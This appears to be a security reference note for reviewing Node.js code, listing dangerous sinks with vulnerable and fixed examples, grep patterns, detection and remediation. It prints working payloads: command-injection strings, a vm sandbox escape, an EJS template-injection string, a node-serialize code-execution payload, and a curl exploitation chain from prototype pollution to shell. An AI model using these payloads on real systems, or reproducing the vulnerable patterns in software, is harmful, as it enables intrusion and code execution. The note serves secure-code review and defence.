# Node-JS-Sink-Taxonomy

This note catalogues the dangerous operations a Node.js reviewer greps for first — process spawning, code evaluation, dynamic module loading, prototype-polluting merges, filesystem path handling, template compilation and the deserialization libraries — and shows, for each, the vulnerable pattern next to the safe one.

> [!warning] Authorized use only
> Every payload below is a working remote-code-execution primitive against a Node process. Run them only against code you own or have written authorization to test, and only on an isolated instance. Pasting a client's proprietary source into a hosted scanner, or executing a proven chain against production because "the code says it works", are both breaches independent of the finding itself.

---

## Overview

Node.js concentrates an unusual amount of danger into a small number of standard-library calls. There is no `SecurityManager`, no `disable_functions`, no `open_basedir`; anything that reaches `child_process` or `eval` reaches the operating system with the full privileges of the process. Reviewing a Node codebase is therefore mostly a matter of enumerating a short, stable list of sinks and asking, for each hit, whether request data can reach the argument.

The sink families, in the order they are worth grepping:

| Family | Representative sinks | Worst outcome |
| --- | --- | --- |
| Process execution | `child_process.exec`, `execSync`, `spawn(…, {shell:true})`, `fork` | RCE as the process user |
| Code evaluation | `eval`, `new Function`, `vm.runInNewContext`, `vm.compileFunction` | RCE (the `vm` module is not a sandbox) |
| Dynamic module loading | `require(userInput)`, dynamic `import()` | Arbitrary local file execution, LFI-to-RCE |
| Prototype pollution | recursive `merge`, `_.defaultsDeep`, `Object.assign` clones, query parsers | Logic bypass, escalation, sometimes RCE via a gadget |
| Path handling | `path.join`, `path.resolve`, `fs.*`, `res.sendFile`, `res.render` | Arbitrary file read/write |
| Template compilation | `ejs.render`, `pug.compile`, `nunjucks.renderString`, `handlebars.compile` | SSTI to RCE |
| Deserialization | `node-serialize`, `funcster`, `cryo`, `js-yaml@3` full schema | RCE |
| Query construction | template-literal SQL, Mongo `$where` / operator injection | Data disclosure, auth bypass |

Two structural facts shape the review. **CommonJS and ESM coexist**, so a grep covering only one module syntax misses half the codebase; and **almost every option object in Node is read by property lookup**, which is why prototype pollution here is not merely a logic bug but a lateral-movement primitive from one sink into another.

---

## How It Works

### Process execution — the `child_process` family

The six entry points differ in exactly one property that matters to a reviewer: whether a shell interprets the string.

| API | Shell by default? | Notes |
| --- | --- | --- |
| `exec(cmd, cb)` | **Yes** | Whole string handed to `/bin/sh` (or `cmd.exe`) |
| `execSync(cmd)` | **Yes** | Same, blocking |
| `execFile(file, args)` | No | Arguments passed as an array, no shell parsing |
| `execFileSync(file, args)` | No | Same, blocking |
| `spawn(cmd, args, opts)` | No — **unless `opts.shell` is truthy** | The `shell` option silently reverts it to `exec` semantics |
| `fork(modulePath, args)` | No | Spawns a new Node process running `modulePath` |

```javascript
// VULNERABLE — request data concatenated into a shell string
const { exec } = require('node:child_process');
app.get('/ping', (req, res) => {
  exec(`ping -c 1 ${req.query.host}`, (err, stdout) => res.type('text').send(stdout));
});
// ?host=127.0.0.1;id            -> command injection
// ?host=$(id)                   -> command substitution
// ?host=127.0.0.1%0aid          -> newline separator
```

```javascript
// SECURE — no shell, arguments as an array, plus an allow-list on the value
const { execFile } = require('node:child_process');
const HOST_RE = /^[a-z0-9.-]{1,253}$/i;

app.get('/ping', (req, res) => {
  const host = String(req.query.host ?? '');
  if (!HOST_RE.test(host)) return res.status(400).send('invalid host');
  execFile('ping', ['-c', '1', '--', host], { timeout: 5000 }, (err, stdout) => {
    res.type('text').send(stdout);
  });
});
```

Three review traps: `execFile('sh', ['-c', userString])` is `exec` in disguise, because the absence of a shell in the API name means nothing when the binary *is* a shell; `spawn('git', ['clone', url])` with no shell is still exploitable through **argument injection** when the binary accepts option-like operands (a `url` beginning with `--upload-pack=` is the classic, and the `--` separator is what stops it); and `fork()` runs the named module in a *new Node process*, so a user-controlled `modulePath` is direct RCE that no `exec` grep will match.

### Code evaluation

`eval` and `new Function` are the obvious pair. Note a Node-specific difference from the browser: **passing a string to `setTimeout`/`setInterval` does not evaluate it in Node** — the timers reject a non-function callback with `ERR_INVALID_ARG_TYPE` (verified on Node v24.18.0). Do not carry the browser habit into a Node review.

The `node:vm` module is the trap that catches inexperienced reviewers, because the API reads like a sandbox and is not one. Node's own documentation states that the `vm` module is not a security mechanism and must not be used to run untrusted code. The reason is that objects passed into the context carry their prototype chain with them, and the prototype chain leads back to `Function`:

```javascript
// VULNERABLE — vm is isolation, not a security boundary
const vm = require('node:vm');
app.post('/calc', (req, res) => {
  res.send(String(vm.runInNewContext(req.body.expr, {})));
});
```

```javascript
// Escape payload submitted as expr — reaches require() through the constructor chain
this.constructor.constructor('return process')().mainModule.require('child_process').execSync('id').toString()
```

The `vm2` package was the usual answer to this problem; its maintainer discontinued the project after a series of critical sandbox escapes, so a dependency on `vm2` in a current codebase is both a finding and a strong signal that nobody has reviewed the dependency tree lately. `isolated-vm` runs guest code in a separate V8 isolate and is the credible option, but it still requires that nothing dangerous be handed across the boundary.

### Dynamic module loading

```javascript
// VULNERABLE — arbitrary module execution and path traversal in one call
app.get('/plugin/:name', (req, res) => {
  const plugin = require(`./plugins/${req.params.name}`);  // ../../uploads/evil
  res.json(plugin.run());
});
```

`require` resolves `.js`, `.json`, `.node` and directories with a `package.json` `main`. Combined with any file-upload primitive it is a complete chain: upload a `.js` file, then `require` it. Dynamic `import()` behaves similarly for ESM and additionally accepts `data:` and `file:` URLs, which widens the reach.

### Prototype-pollution-prone merges

Pollution needs a write of the form `obj[a][b] = c` where `a` is attacker-controlled and can be `__proto__` (or `constructor` followed by `prototype`). Recursive merge helpers are the canonical source:

```javascript
// VULNERABLE — the classic recursive merge
function merge(target, source) {
  for (const key in source) {
    if (typeof source[key] === 'object' && source[key] !== null) {
      if (!target[key]) target[key] = {};
      merge(target[key], source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
}
merge(config, JSON.parse(req.body));   // {"__proto__":{"isAdmin":true}}
```

An important nuance for accuracy in a report: **`JSON.parse` on its own does not pollute.** `JSON.parse('{"__proto__":{"a":1}}')` produces an object with an *own* property literally named `__proto__`; `({}).a` remains `undefined`. Verified on Node v24.18.0. The pollution happens in the *subsequent* merge, copy or assignment loop, which is where your finding must point.

```javascript
// SECURE — reject the dangerous keys, iterate own properties only, use a null-prototype target
const BLOCKED = new Set(['__proto__', 'constructor', 'prototype']);

function safeMerge(target, source) {
  for (const key of Object.keys(source)) {
    if (BLOCKED.has(key)) continue;
    const value = source[key];
    if (value && typeof value === 'object' && !Array.isArray(value)) {
      if (!Object.hasOwn(target, key)) target[key] = Object.create(null);
      safeMerge(target[key], value);
    } else {
      target[key] = value;
    }
  }
  return target;
}
```

Library-level instances of the same bug are common: lodash `defaultsDeep` below 4.17.12 is **CVE-2019-10744** (CVSS v3.1 base 9.1, `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:H`), which describes the function being "tricked into adding or modifying properties of `Object.prototype` using a constructor payload". Check `package-lock.json` for the resolved version, not `package.json` for the range.

Gadget availability is **runtime-version dependent**, and this is worth testing rather than assuming. Older Node lines allowed a polluted `Object.prototype.shell` or `Object.prototype.env` to be picked up by `child_process` option lookups; on Node v24.18.0 neither fires — `spawnSync('echo', ['hi; touch /tmp/x'], {})` with `Object.prototype.shell = '/bin/sh'` executed without a shell and created no file. Current Node normalizes spawn options without inheriting from `Object.prototype`. Determine the target's actual runtime before claiming a pollution-to-RCE chain; where the runtime is hardened, the finding is still real but the impact is escalation and logic bypass. See [[Server-Side-Prototype-Pollution]] and [[Prototype-Pollution-Gadgets]] for gadget hunting.

### Path handling

```javascript
// VULNERABLE — path.join does not confine anything
app.get('/download', (req, res) => {
  res.sendFile(path.join('/srv/files', req.query.name));   // ?name=../../etc/passwd
});
```

`path.join` normalises `..` segments *after* concatenation, which is exactly what lets the traversal out. `path.resolve(base, userInput)` is worse: if `userInput` is absolute, the base is discarded entirely. Modern Node rejects paths containing NUL bytes with `ERR_INVALID_ARG_VALUE`, so the old null-byte truncation trick is dead — do not report it against a current runtime.

```javascript
// SECURE — resolve, then prove containment; or let Express do it with root
const BASE = path.resolve('/srv/files');

app.get('/download', (req, res) => {
  const full = path.resolve(BASE, String(req.query.name ?? ''));
  if (full !== BASE && !full.startsWith(BASE + path.sep)) return res.sendStatus(403);
  res.sendFile(full);
});

// Alternative: res.sendFile refuses to escape root, and rejects ".." by default
app.get('/download2', (req, res) => {
  res.sendFile(String(req.query.name ?? ''), { root: BASE, dotfiles: 'deny' });
});
```

Also review `res.render(userControlledViewName)` — the view resolver walks the views directory and a traversal there renders arbitrary templates, which combines with an upload primitive into SSTI.

### Template engines

The distinction that decides exploitability is **whether user data becomes part of the template text or stays in the context object**.

```javascript
// VULNERABLE — user string compiled AS a template (SSTI)
const ejs = require('ejs');
app.get('/hi', (req, res) => res.send(ejs.render(`<h1>Hello ${req.query.name}</h1>`)));
// ?name=<%= process.mainModule.require('child_process').execSync('id') %>
```

```javascript
// SECURE — fixed template, user data passed as context and auto-escaped
app.get('/hi', (req, res) => res.render('greeting', { name: req.query.name }));
```

Per-engine notes worth carrying into a review: `nunjucks.renderString` and `pug.compile`/`pug.render` on a user string are the same bug as above; Handlebars is logic-less and therefore the hardest of the group to escalate from, though gadget-based escapes exist (see [[SSTI-in-Handlebars]]); and several engines accept an options object whose members are read by property lookup, so a prototype pollution finding upstream can turn a "safe" `res.render` into a template-injection sink. [[Detecting-SSTI]] covers the detection payloads.

### Deserialization libraries

```javascript
// VULNERABLE — node-serialize evaluates embedded function bodies on unserialize
const serialize = require('node-serialize');
app.get('/', (req, res) => {
  if (req.cookies.profile) serialize.unserialize(Buffer.from(req.cookies.profile, 'base64').toString());
  res.send('ok');
});
```

```javascript
// Payload shape: the _$$ND_FUNC$$_ marker plus a trailing () makes it an IIFE
{"rce":"_$$ND_FUNC$$_function(){ require('child_process').execSync('id > /tmp/pwned'); }()"}
```

This is **CVE-2017-5941** — "Untrusted data passed into the `unserialize()` function can be exploited to achieve arbitrary code execution by passing a JavaScript Object with an Immediately Invoked Function Expression (IIFE)" — affecting `node-serialize` 0.0.4 and earlier, CVSS v3.1 base 9.8 (`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`). `funcster` and `cryo` occupy the same niche and deserve the same suspicion.

YAML deserves its own line because the safe default moved. In **js-yaml 3.x**, `load()` used the full schema and honoured the `!!js/function` type; `safeLoad()` was the restricted variant. In **js-yaml 4.x**, `safeLoad` was removed and `load()` defaults to the safe schema. So `yaml.load(userInput)` is a critical finding on a 3.x dependency and normal practice on 4.x — resolve the version before you write the report. `JSON.parse` itself executes nothing.

---

## Finding It

Fingerprint first, then grep. `package.json` and `package-lock.json` tell you which sinks can even exist.

```bash
# 1. What is this project made of?
cat package.json
jq -r '.dependencies, .devDependencies | keys[]?' package.json 2>/dev/null | sort -u
grep -c '"resolved"' package-lock.json 2>/dev/null   # lockfile present => review resolved versions

# 2. Known-dangerous dependencies
grep -nE '"(node-serialize|funcster|cryo|vm2|serialize-to-js|js-yaml|lodash|handlebars|ejs|pug|nunjucks)"' package.json package-lock.json
```

```bash
# 3. Process execution
rg -n --type js --type ts "child_process|\bexec\(|execSync\(|execFile|spawn\(|spawnSync|\.fork\("
rg -n --type js --type ts "shell\s*:\s*(true|['\"])"        # spawn/execFile reverted to shell semantics

# 4. Code evaluation and dynamic loading
rg -n --type js --type ts "\beval\(|new Function\(|node:vm|require\(['\"]vm['\"]\)|runInNewContext|runInThisContext|compileFunction"
rg -n --type js --type ts "require\([^'\"]|import\([^'\"]"   # non-literal module specifier

# 5. Prototype pollution surfaces
rg -n --type js --type ts "for\s*\(\s*(const|let|var)?\s*\w+\s+in\s+" -A4 | rg -n "\[\w+\]\s*="
rg -n --type js --type ts "defaultsDeep|merge\(|mergeWith|deepMerge|extend\(|Object\.assign\(|set\(.*,.*,.*\)"

# 6. Path and filesystem
rg -n --type js --type ts "path\.(join|resolve|normalize)\(" -A2 | rg -n "req\.|params|query|body"
rg -n --type js --type ts "sendFile|res\.download|createReadStream|readFile|writeFile|unlink|express\.static"

# 7. Templates and queries
rg -n --type js --type ts "renderString|\.compile\(|ejs\.render\(|pug\.(render|compile)|res\.render\([^'\"]"
rg -n --type js --type ts '\.query\(`|\.query\(.*\+|\$where|\$function|sequelize\.query'
```

Triage rule, identical to every other language: a sink whose every argument is a string literal is not a finding. Keep only the hits where an argument is a variable, then trace that variable backwards. [[Source-to-Sink-Taint-Tracing]] is the procedure; [[Static-Analysis-Rule-Authoring]] shows how to encode these patterns once you have confirmed them.

Two Node-specific mapping steps repay the effort: reconstruct the Express middleware order in file order (a guard registered *after* a route never runs for it), and read the body-parser configuration — `express.urlencoded({ extended: true })` uses `qs`, which parses `a[b][c]=1` into nested objects and so turns a flat form post into a pollution payload, while `extended: false` produces flat keys only.

---

## Exploitation

A representative chain, each link proved separately before being joined.

**Link 1 — pollute.** A settings endpoint deep-merges the JSON body into a per-user config object. `POST /api/settings` with `{"__proto__":{"role":"admin"}}` sets `role` on every object in the process that does not define its own.

```bash
curl -s -X POST http://target.local:3000/api/settings \
  -H 'Content-Type: application/json' \
  --data '{"__proto__":{"role":"admin"}}'
```

**Link 2 — escalate.** An authorization check written as `if (user.role === 'admin')` now passes for a user object loaded from the database without an explicit `role` column. Confirm by requesting an admin-only route with the ordinary session cookie.

```bash
curl -s -b 'sid=<ordinary-session>' http://target.local:3000/admin/users | head
```

**Link 3 — reach a sink.** The admin panel exposes a diagnostics endpoint that shells out. With the escalated role, the command-injection sink from the first section is now reachable:

```bash
curl -s -b 'sid=<ordinary-session>' \
  --data-urlencode 'host=127.0.0.1; id' \
  http://target.local:3000/admin/diagnostics/ping
```

**Link 4 — script it.** The deliverable is one idempotent script running unauthenticated to shell against a freshly reset instance. Restarting the process clears prototype pollution, so the script must re-pollute on every run rather than assume state. Where the runtime is hardened against option-lookup gadgets, substitute a different final link — a `require` of an uploaded file, or a template compiled from a polluted view path; the chain shape is unchanged and only link 3 moves.

---

## Impact

| Sink family | Typical impact | Severity driver |
| --- | --- | --- |
| `exec` / `execSync` with concatenated input | Remote code execution as the Node process user | Unauthenticated reachability; container vs host |
| `spawn` with `shell:true`, or argument injection into `spawn`/`execFile` | RCE or file write, depending on the target binary | Whether `--` separates options from operands |
| `eval` / `new Function` / `vm` | Remote code execution | `vm` gives no mitigation at all |
| Dynamic `require` / `import()` | Local file execution; RCE when paired with upload | Whether an upload primitive exists |
| Prototype pollution | Authorization bypass, logic corruption, sometimes RCE | Runtime version; availability of a gadget |
| Path traversal in `fs` / `sendFile` | Arbitrary file read; arbitrary write where the sink writes | Read of `.env`, private keys, or source |
| Template string compiled from input | SSTI to RCE | Engine capability (EJS/Pug/Nunjucks high, Handlebars lower) |
| `node-serialize` / `funcster` / js-yaml 3 `load` | Remote code execution | Reachability from an unauthenticated route |
| Template-literal SQL / Mongo operator injection | Data disclosure, authentication bypass | Whether the driver forbids operators in values |

Node processes usually run as a non-root user inside a container, so the honest severity narrative is normally "code execution in the application container, with whatever its service account can reach" — read the deployment manifests before assigning an impact.

---

## Detection

Defenders looking for these sinks being exercised, and reviewers wanting runtime confirmation, have several signals:

- **Unexpected child processes.** A Node service that never legitimately forks should produce no `sh`/`cmd.exe` children. On Linux, auditd or eBPF tooling watching `execve` where the parent is `node` is a high-signal, low-noise rule. Container runtimes expose the same through process events.
- **The permission model as a tripwire.** Node's permission system (`--permission`, with `--allow-fs-read`, `--allow-fs-write`, `--allow-child-process`, `--allow-worker`, `--allow-addons`, `--allow-inspector`, `--allow-wasi`; verified present on v24.18.0) denies the operation and raises `ERR_ACCESS_DENIED`, and `--disallow-code-generation-from-strings` (a V8 option surfaced by Node, also verified on v24.18.0) makes `eval` and `new Function` throw. Both turn a silent exploit into a logged failure.
- **Request-shape rules at the edge.** JSON bodies or query strings carrying `__proto__`, `constructor` or `prototype` as *keys* are almost never legitimate; log them as early warning of pollution probing. Alerting matters more than blocking, because the bypasses are well known.
- **Prototype integrity checks.** A startup snapshot of `Object.getOwnPropertyNames(Object.prototype)` compared periodically against the live object detects pollution that persisted in the process, which no request log will show.
- **Dependency telemetry.** `npm audit --production` and a build-time SBOM catch the library-level instances (`node-serialize`, lodash below 4.17.12, js-yaml 3.x) without any code reading — see [[Dependency-and-SCA-Review]] — and logging the resolved view path on every `res.render` exposes traversal into the view resolver.

---

## Remediation

Fixes, ordered by the family they close:

- **Never build a shell string.** Use `execFile`/`spawn` with an argument array, no `shell` option, and a `--` separator before user-supplied operands. Validate the value against an allow-list regex anyway — defence in depth costs one line.
- **Delete `eval` and `new Function` from server code.** Where a computed expression is genuinely required, use a purpose-built expression parser with a fixed grammar, not a JavaScript evaluator. Do not substitute `node:vm`; if isolation is required, use `isolated-vm` and hand nothing dangerous across the boundary.
- **Make module specifiers static.** Replace `require(userInput)` with an explicit map from a validated key to a statically imported module; where dynamic plugin loading is unavoidable, load only from a directory no upload path can write to.
- **Close pollution at the write site**, not at the edge. Reject `__proto__`, `constructor` and `prototype` keys; iterate `Object.keys`/`Object.hasOwn` rather than `for…in`; use `Object.create(null)` or a `Map` for anything keyed by user input; prefer schema validation (Zod, Ajv with `additionalProperties: false`) that discards unknown keys entirely. `Object.freeze(Object.prototype)` and Node's `--frozen-intrinsics` (experimental, present on v24.18.0) are useful hardening but must be tested — they break libraries that mutate builtins.
- **Confine paths by proof, not by hope.** `path.resolve` the candidate, then require `full === BASE || full.startsWith(BASE + path.sep)`; for static assets prefer `res.sendFile(name, { root })` or `express.static`, which enforce the root themselves.
- **Keep user data in the template context.** Compile templates from files that ship with the application, never build template text from input, never take the view name from a request parameter, and leave auto-escaping on.
- **Do not deserialize untrusted input into code.** Use `JSON.parse` with a schema validator. Remove `node-serialize`, `funcster` and `cryo`. Upgrade `js-yaml` to 4.x, where `load()` is safe by default; on 3.x, call `safeLoad`.
- **Parameterise queries.** Driver placeholders for SQL; for MongoDB, reject values that are objects where a scalar is expected, and never enable `$where`.
- **Run with least privilege and pin dependencies.** Non-root user, read-only root filesystem, restricted egress and the Node permission model enabled change what an exploited bug is worth; a committed lockfile plus `npm audit` in CI closes the library-level instances.

---

## References

- [Node.js documentation — `child_process`](https://nodejs.org/api/child_process.html)
- [Node.js documentation — `vm` (executing JavaScript)](https://nodejs.org/api/vm.html)
- [Node.js documentation — permission model](https://nodejs.org/api/permissions.html)
- [NVD — CVE-2017-5941 (node-serialize `unserialize` RCE)](https://nvd.nist.gov/vuln/detail/CVE-2017-5941)
- [NVD — CVE-2019-10744 (lodash `defaultsDeep` prototype pollution)](https://nvd.nist.gov/vuln/detail/CVE-2019-10744)
- [js-yaml — README and API notes](https://github.com/nodeca/js-yaml)
- [OWASP — NodeJS Security Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Nodejs_Security_Cheat_Sheet.html)
- [OWASP — Prototype Pollution Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Prototype_Pollution_Prevention_Cheat_Sheet.html)

---

## Related

- [[Source-Code-Review-Methodology]] — the review workflow this taxonomy plugs into.
- [[Source-to-Sink-Taint-Tracing]] — how to prove a request value actually reaches one of these sinks.
- [[PHP-Sink-Taxonomy]] — the equivalent sink list for PHP codebases.
- [[Java-Sink-Taxonomy]] — the equivalent sink list for JVM codebases.
- [[Python-Sink-Taxonomy]] — the equivalent sink list for Python codebases.
- [[DotNet-Sink-Taxonomy]] — the equivalent sink list for .NET codebases.
- [[Framework-Specific-Review]] — how the Express review differs from Laravel, Spring and ASP.NET.
- [[Server-Side-Prototype-Pollution]] — exploiting the pollution primitive on the server.
- [[Prototype-Pollution-Gadgets]] — the gadget catalogue that turns pollution into impact.
- [[SSTI-in-Handlebars]] — escalating template injection in the logic-less engine.
- [[OS-Command-Injection]] — the black-box view of the `child_process` family.
- [[NoSQL-Injection-in-Web-Applications]] — Mongo operator injection reached from these query sinks.
- [[Serialization-and-Templating/Insecure-Deserialization/Insecure-Deserialization|Insecure Deserialization]] — the vulnerability class behind `node-serialize` and js-yaml 3.
- [[Dependency-and-SCA-Review]] — finding the library-level instances without reading code.
- [[Static-Analysis-Rule-Authoring]] — encoding these patterns as reusable rules.
